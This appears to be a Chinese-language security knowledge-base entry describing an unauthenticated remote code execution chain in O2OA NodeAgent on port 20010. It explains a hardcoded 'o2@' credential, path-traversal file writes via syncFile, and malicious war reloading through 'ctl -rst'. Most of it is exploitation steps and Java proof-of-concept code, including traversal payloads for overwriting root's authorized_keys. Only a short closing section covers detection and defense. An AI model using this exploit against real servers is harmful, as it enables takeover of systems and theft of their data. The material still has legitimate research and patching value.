---
id: web-java-component-o2oa-nodeagent-20010-unauth-syncfile-war-rce
title: O2OA NodeAgent 20010 未授权 + 固定 credential：syncFile 路径穿越任意文件写（SSH 公钥）与 ctl -rst 重载恶意 war RCE
type: scenario
domain: web
path: web/java/component
technique: o2oa-nodeagent-unauth-syncfile-ctl-war-reload-rce
affected_versions: O2OA <= v9.1.3
tags:
- java
- o2oa
- nodeagent
- unauth
- arbitrary-file-write
- war
- rce
- socket
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1059
  verified_at: '2026-12-11T02:58:13+08:00'
  notes: 已对照原文全文与图07/08/12/15/27核对：NodeAgent 20010无鉴权、credential为Crypto.rsaEncrypt('o2@',服务端公钥)且服务端仅校验解密串前缀、syncFile用Config.base()+用户路径直接FileOutputStream无过滤可穿越写authorized_keys/war、command ctl -rst重载war触发ThisApplication；affected_versions已按原文标题设为O2OA <= v9.1.3；与既有O2OA默认口令JNDI卡不同入口
url: /docs/web/java/component/web-java-component-o2oa-nodeagent-20010-unauth-syncfile-war-rce/
draft: false
kb_aliases:
- O2OA 前台 RCE
- O2OA NodeAgent 未授权
- 20010 端口 syncFile
- o2oa authorized_keys 上传
- ctl -rst war 重载
- o2oa<=v9.1.3
---

## 一句话结论

O2OA 的 NodeAgent 在 20010 端口监听并直接接收加密 JSON 指令，端口无鉴权、credential 只是用服务端公钥对固定口令 `o2@` 做 RSA 加密（公钥写在源码/客户端中），因此任何人都能发送 `syncFile:<路径>` 指令把任意内容写到任意路径（路径未做穿越过滤），例如覆盖 `/root/.ssh/authorized_keys` 或写入恶意 war；再发送 `command:ctl -rst <服务名>` 让服务端重新加载该 war，触发恶意 `ThisApplication` 代码执行，完成前台未授权 RCE。

## 原理

- **NodeAgent 监听与协议**：`NodeAgent` 的 `run` 函数监听 20010 端口，接收客户端 `DataOutputStream.writeUTF` 发送的 JSON，字段包括 `command` 与 `credential`；服务端用自身私钥解密 credential 并与固定口令比对，口令来自源码常量 `o2@`，并非随机/每实例下发。
- **凭证可复刻**：既然公钥固定且在项目中可获取，攻击者用同一公钥对 `o2@` 做 RSA 加密即可得到合法 credential；任何能访问 20010 端口的人都可构造请求。
- **syncFile 任意文件写**：服务端解析 `syncFile:<path>` 后，随后读取客户端 `writeUTF` 传来的第二个路径字符串和原始字节流写入文件；路径没有 `realpath`/白名单校验，可用 `../../../../../root/.ssh/authorized_keys` 穿越到任意位置（Linux 下上传 SSH 公钥；Windows 下写计划任务/启动目录等）。
- **ctl 命令与 war 重载**：`command:` 前缀的指令进入 `Commands` 静态函数，按命令名分派到具体 action；`ctl -rst <服务名>` 的 `execute` 会先停止对应服务，用 `JarResource.newJarResource(base).copyTo(dir)` 把 store 中的 war 释放到目标目录，再 `app.start()` 启动。启动时初始化 `ThisApplication`，恶意 war 中的代码随之执行。
- **组合链**：先用 `syncFile` 把恶意 war 覆盖到 store 下的目标 war（或先上传任意文件），再用 `ctl -rst` 重新加载，文件写原语就升级为命令执行；若目标为 Linux 且 SSH 开放，也可只上传 authorized_keys 直接登录。
- **根因**：管理面（NodeAgent）本应仅内网/本机可达并做认证，实际把固定口令当作认证、把路径与命令都交给未校验的 socket 指令处理。

## 触发条件

- 目标 O2OA（原文标题标注 O2OA <= v9.1.3）启用 NodeAgent，20010 端口可从攻击者侧访问（默认可能仅内网，配置不当会暴露）。
- NodeAgent 的 credential 校验使用固定口令 `o2@` 与固定公钥，未做随机化/实例绑定。
- `syncFile` 的文件写入路径未做规范化/白名单；`ctl -rst` 命令对 war 名称与服务名可控。
- 攻击者能访问 O2OA 的 store 目录对应路径（通过 syncFile 穿越写入）。

## 利用步骤

1. 确认 20010 端口可连，准备与服务端相同版本的 O2OA 客户端依赖（或直接使用项目类 `Crypto`、`XGsonBuilder`、`Config`）。
2. 构造命令：`{"command":"syncFile:/../../../../../root/.ssh/authorized_keys","credential":"<RSA(o2@, 公钥)>"}`，`writeUTF` 发送 JSON 后，再 `writeUTF` 目标路径，最后写入公钥文件字节。
3. Linux 目标：用对应私钥 `ssh -i key root@target` 登录，逃逸/接管完成。
4. 命令执行路线：把恶意 war（在 `ThisApplication` 中加入命令执行代码）通过 syncFile 写到 `/store/x_mind_assemble_control.war`（或目标服务的 war 路径）。
5. 发送 `{"command":"command:ctl -rst x_mind_assemble_control","credential":"<同上>"}`，服务端停止并重新释放/启动 war，恶意代码执行。
6. 需要更隐蔽时把 war 中的命令执行改为内存马/回连（原文提及参考 Jetty 内存马）。

## PoC

发送 syncFile（Java，依赖项目类）：

```java
Map<String, Object> commandObject = new HashMap<>();
commandObject.put("command", "syncFile:" + "/../../../../../root/.ssh/authorized_keys");
commandObject.put("credential", Crypto.rsaEncrypt("o2@", Config.publicKey()));

dos.writeUTF(XGsonBuilder.toJson(commandObject));
dos.flush();
dos.writeUTF("/../../../../../root/.ssh/authorized_keys");
dos.flush();
// 随后写入 authorized_keys 字节流
byte[] bytes = readFileToBytes("/tmp/authorized_keys");
try (ByteArrayInputStream bis = new ByteArrayInputStream(bytes)) {
    byte[] buf = new byte[1024];
    int len;
    while ((len = bis.read(buf, 0, buf.length)) != -1) { dos.write(buf, 0, len); dos.flush(); }
}
```

重载 war：

```java
Map<String, Object> commandObject = new HashMap<>();
commandObject.put("command", "command:" + "ctl -rst x_mind_assemble_control");
commandObject.put("credential", Crypto.rsaEncrypt("o2@", "<服务端公钥>"));
dos.writeUTF(XGsonBuilder.toJson(commandObject));
dos.flush();
```

## 变体与关联

- 变体：`syncFile` 目标可为 Windows 计划任务、启动目录、Web 目录等；不限于 authorized_keys。
- 变体：`command:` 分派支持其他内置命令（如 version 查看版本）；`ctl -rst` 之外的命令若可触发加载/启动，同样可配合文件写升级为 RCE。
- 关联：Java 组件未授权文件上传/写入类卡（war/jar 热部署）、SSH authorized_keys 上传类卡。
- 边界：20010 仅本机/内网不可达、credential 改为每实例随机密钥、或 syncFile 做 realpath 白名单时，本链不成立。

## 检测与防御

- 检测：20010 端口的异常 TCP 连接与 `syncFile`/`command:` 指令；store 目录与 `.ssh/authorized_keys` 被非预期写入；war 文件哈希变化与异常服务重启。
- 防御：NodeAgent 仅绑定 127.0.0.1/内网并加认证（每实例随机密钥、双向 TLS）；`syncFile` 路径做 realpath + 白名单目录校验；`ctl`/命令分派做白名单与调用者鉴权；升级 O2OA 至修复版本。
- 加固：文件完整性监控（war/authorized_keys/计划任务）；最小权限运行 O2OA；对管理端口做网络隔离。
